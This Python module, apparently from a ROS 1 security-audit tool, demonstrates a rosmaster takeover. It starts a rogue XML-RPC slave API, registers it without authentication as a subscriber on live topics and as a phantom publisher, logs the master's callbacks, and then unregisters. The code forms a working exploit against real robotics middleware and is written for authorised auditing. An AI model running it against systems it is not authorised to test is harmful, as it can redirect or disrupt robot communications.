"""ros1_master_takeover: attempt to take control of the rosmaster by registering
the attacker as an alternate master URI over XML-RPC.

Attack: register a publisher/subscriber with a callerID that causes the master
to call back to the attacker (slave API). Demonstrates that without
authentication, an attacker can redirect other nodes' TCPROS connections.

PHASE: exploit. Severity is CRITICAL only if the master calls back to the
attacker’s slave API (`received_callbacks` is non-empty); otherwise report HIGH
with "potential" confidence. Unauthenticated registration is itself a weakness,
but traffic interception has not been confirmed."""
from __future__ import annotations

import json
import threading
import time
from typing import Any
from xmlrpc.server import SimpleXMLRPCServer

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    detect_outbound_ip,
    xmlrpc_proxy,
)

CALLER_ID = "/rosario_master_takeover"


class _SlaveAPIHandler:
    """Minimal ROS 1 slave API that accepts callbacks from the master."""

    def __init__(self, log) -> None:
        self.log = log
        self.received_callbacks: list[dict] = []

    def publisherUpdate(self, caller_id: str, topic: str, publishers: list) -> list:
        self.log.warning(f"[TAKEOVER] publisherUpdate callback: caller={caller_id}, topic={topic}, pubs={publishers}")
        self.received_callbacks.append({
            "event": "publisherUpdate",
            "caller_id": caller_id,
            "topic": topic,
            "publishers": publishers,
            "timestamp": time.time(),
        })
        return [1, "ok", 0]

    def requestTopic(self, caller_id: str, topic: str, protocols: list) -> list:
        self.log.warning(f"[TAKEOVER] requestTopic: {topic} from {caller_id}")
        self.received_callbacks.append({
            "event": "requestTopic",
            "caller_id": caller_id,
            "topic": topic,
        })
        # Return TCPROS with an invalid IP (demo — does not actually connect)
        return [1, "ok", ["TCPROS", "0.0.0.0", 0]]

    def getMasterUri(self, caller_id: str) -> list:
        return [1, "ok", ""]

    def getSubscriptions(self, caller_id: str) -> list:
        return [1, "ok", []]

    def getPublications(self, caller_id: str) -> list:
        return [1, "ok", []]

    def paramUpdate(self, caller_id: str, param_key: str, param_value: Any) -> list:
        self.log.info(f"[TAKEOVER] paramUpdate: {param_key}={param_value}")
        return [1, "ok", 0]

    def getBusStats(self, caller_id: str) -> list:
        return [1, "ok", [[], [], []]]

    def getBusInfo(self, caller_id: str) -> list:
        return [1, "ok", []]

    def getPid(self, caller_id: str) -> list:
        return [1, "ok", 0]

    def shutdown(self, caller_id: str, msg: str = "") -> list:
        return [1, "ok", 0]


class ROS1MasterTakeoverModule(AttackModule):
    MODULE_NAME = "ros1_master_takeover"
    SUPPORTS_SNAPSHOT = True
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 30
    DESCRIPTION = "Demonstrates rosmaster takeover by registering a slave API that receives callbacks from the master."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")

    def run(self, params: TargetParams) -> AuditReportSchema:
        master = xmlrpc_proxy(params.master_uri)
        duration = min(params.duration_seconds, 30)

        # 1. Verificar conectividad
        try:
            code, msg, state = master.getSystemState(CALLER_ID)
            if code != 1:
                raise RuntimeError(f"rosmaster error: {code}")
        except Exception as e:
            raise ConnectionError(f"Could not connect to rosmaster: {e}")

        publishers, subscribers, services = state
        node_count = len(set(n for tl in [publishers, subscribers, services] for _, nodes in tl for n in nodes))

        self.log.info(f"Connected to rosmaster. {node_count} active nodes.")

        # 2. Start a mini slave API on a dynamic port
        # detect_outbound_ip(target_ip) (base.py), not a fixed 8.8.8.8 address: in a
        # lab/LAN without internet access, connecting to 8.8.8.8 failed and
        # this module silently fell back to "127.0.0.1" — the rosmaster
        # would then call back to ITS OWN loopback instead of
        # the attacker, and the module underreported "no callbacks" (HIGH
        # "potential" rather than CRITICAL) due to a network artifact, not due to
        # a real absence of vulnerability. Calculating the route to the target
        # directly works both in the lab and on any real LAN.
        local_ip = detect_outbound_ip(params.target_ip) or "127.0.0.1"
        handler = _SlaveAPIHandler(self.log)
        server = SimpleXMLRPCServer(("0.0.0.0", 0), allow_none=True, logRequests=False)
        server.register_instance(handler)
        slave_port = server.server_address[1]
        slave_uri = f"http://{local_ip}:{slave_port}/"
        self.log.info(f"Slave API escuchando en {slave_uri}")

        server_thread = threading.Thread(target=server.serve_forever, daemon=True)
        server_thread.start()

        findings: list[Finding] = []
        evidence: dict = {
            "master_uri": params.master_uri,
            "slave_uri": slave_uri,
            "node_count_before": node_count,
            "registered_topics": [],
            "callbacks_received": [],
        }

        try:
            # 3. Register as a subscriber/publisher on existing topics
            # This makes the master send publisherUpdate callbacks to our slave URI
            registered_topics = []

            for topic, pub_nodes in publishers[:5]:  # max 5 topics
                try:
                    code2, msg2, _ = master.registerSubscriber(
                        CALLER_ID, topic, "*", slave_uri
                    )
                    if code2 == 1:
                        registered_topics.append(topic)
                        self.log.warning(f"[TAKEOVER] Registered as subscriber on {topic} with URI {slave_uri}")
                except Exception as e:
                    self.log.warning(f"Error registering on {topic}: {e}")

            evidence["registered_topics"] = registered_topics

            if registered_topics:
                findings.append(
                    Finding(
                        title=f"Malicious slave URI registered on {len(registered_topics)} topics",
                        description=f"The attacker successfully registered its slave URI ({slave_uri}) as a subscriber "
                                    f"en {len(registered_topics)} unauthenticated rosmaster topics. "
                                    f"The master will now send publisherUpdate callbacks to the attacker.",
                        evidence=f"Topics: {registered_topics}",
                        severity=Severity.CRITICAL,
                    )
                )

            # 4. Also register as a publisher on /rosario_takeover_probe
            try:
                code3, _, _ = master.registerPublisher(
                    CALLER_ID, "/rosario_takeover_probe", "std_msgs/String", slave_uri
                )
                if code3 == 1:
                    self.log.warning("[TAKEOVER] Registered as a phantom publisher on /rosario_takeover_probe")
                    findings.append(
                        Finding(
                            title="Phantom publisher registered with rosmaster",
                            description="A publisher with an arbitrary URI was registered without authentication. "
                                        "If a node subscribed to this topic, it would contact the attacker via "
                                        "requestTopic — but that was not observed here (no real node is "
                                        "subscribed to /rosario_takeover_probe); only the registration is confirmed "
                                        "itself was accepted without verification.",
                            evidence=f"Publisher URI: {slave_uri}",
                            severity=Severity.HIGH,
                            confidence="potential",
                        )
                    )
            except Exception:
                pass

            # 5. Esperar callbacks
            self.log.info(f"Waiting for callbacks from the master ({duration}s)...")
            time.sleep(duration)

            evidence["callbacks_received"] = handler.received_callbacks

            if handler.received_callbacks:
                self.log.warning(f"[TAKEOVER] Received {len(handler.received_callbacks)} callbacks from master/nodes")
                findings.append(
                    Finding(
                        title=f"Master sent {len(handler.received_callbacks)} callbacks to the malicious slave",
                        description="The rosmaster actively contacted the attacker's slave URI, "
                                    "confirming that the takeover works.",
                        evidence=json.dumps(handler.received_callbacks[:5], indent=2),
                        severity=Severity.CRITICAL,
                    )
                )

            # 6. Limpiar registros
            for topic in registered_topics:
                try:
                    master.unregisterSubscriber(CALLER_ID, topic, slave_uri)
                except Exception:
                    pass
            try:
                master.unregisterPublisher(CALLER_ID, "/rosario_takeover_probe", slave_uri)
            except Exception:
                pass

        finally:
            server.shutdown()
            # shutdown() only stops the serve_forever() loop; without this
            # listening socket is not explicitly released (enmascarado hoy
            # because --max-tasks-per-child=1 recycles the entire process after
            # each task — but this is a latent fd leak if that policy changes).
            server.server_close()

        # General exposure finding: unauthenticated registration is verified
        # (code==1 from the master), but "redirect TCPROS traffic" is only confirmed if the master
        # actually called back to the attacker slave (see callback finding above) —
        # requestTopic in this module is a demo stub that does not complete a real TCPROS connection.
        callback_confirmed = bool(handler.received_callbacks)
        findings.append(
            Finding(
                title="rosmaster accepts unauthenticated registrations",
                description="The ROS 1 rosmaster does not implement authentication. "
                            "Any node on the network can register publishers/subscribers with arbitrary URIs." + (
                                " This run also confirmed a callback "
                                "to the attacker slave URI (see callback finding), which enables "
                                "intercept/redirect TCPROS traffic."
                                if callback_confirmed else
                                " This run did not confirm an actual callback from the master to the attacker's slave, "
                                "so TCPROS traffic interception is a "
                                "plausible protocol capability, not an effect observed here."
                            ),
                evidence=f"master_uri: {params.master_uri}",
                severity=Severity.CRITICAL if callback_confirmed else Severity.HIGH,
                confidence="confirmed" if callback_confirmed else "potential",
            )
        )

        overall_severity = Severity.CRITICAL if callback_confirmed else Severity.HIGH

        self.log.success("Takeover demo complete")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=overall_severity,
            summary=f"Takeover {'confirmed' if callback_confirmed else 'not confirmed'}: "
                    f"{len(registered_topics) if 'registered_topics' in evidence else 0} topics registered, "
                    f"{len(handler.received_callbacks)} callbacks recibidos.",
            findings=findings,
            raw_output=json.dumps(evidence, indent=2),
            success=True,
        )
